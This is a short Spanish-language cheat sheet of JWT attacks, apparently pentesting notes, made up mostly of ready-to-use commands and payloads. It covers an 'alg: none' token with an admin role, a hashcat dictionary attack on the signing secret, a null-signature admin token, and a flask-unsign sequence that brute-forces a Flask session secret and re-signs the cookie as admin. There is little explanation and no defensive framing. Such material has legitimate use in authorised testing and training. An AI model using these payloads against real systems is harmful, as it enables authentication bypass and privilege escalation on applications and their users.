# 🦕 ꧁𓊈Json Web Token𓊉꧂

**`⃤⃞⃟⃤`** Alg None.
> Se cambia el alg por none y algun campo del payload.
```json
{
  "header": {
    "alg": "none", 
    "typ": "JWT"
  },
  "payload": {
    "sub": "1001",
    "name": "test",
    "role": "admin"
  },
  "signature": ""
}
```
**`⃤⃞⃟⃤`** Ataque de Diccionario.
```json
hashcat -a 0 -m 16500 "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9" JWTSECRETS.txt
```
**`⃤⃞⃟⃤`** Null Signature.
> Un JWT estandar tiene tres partes separadas por puntos: header.payload.signature. En una prueba de firma nula, la tercera parte queda vacía:
```json
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAxIiwibmFtZSI6ImFuYSIsInJvbGUiOiJhZG1pbiJ9.
```
**`⃤⃞⃟⃤`** JWT Flask.
>  1. Decodificar
>  2. Buscar la Wordlist
>  3. Bruteforce
>  4. Modificar y Firmar
```json
1. flask-unsign --decode --cookie 'eyJhZG1pbiI6ImZhbHNlIiwidXNlcm5hbWUiOiJndWVzdCJ9.akLKfA.ycMJKgLMMC3HhZQ0kkoNWuoPFL0'
2. flask-unsign-wordlist
3. flask-unsign --unsign --cookie 'eyJhZG1pbiI6ImZhbHNlIiwidXNlcm5hbWUiOiJndWVzdCJ9.akLKfA.ycMJKgLMMC3HhZQ0kkoNWuoPFL0' --wordlist all.txt
4. flask-unsign --sign --cookie "{'admin': 'true', 'username': 'guest'}" --secret 's3cr3t'
```
 https://github.com/paradoxis/flask-unsign
 
 https://github.com/iangcarroll/cookiemonster
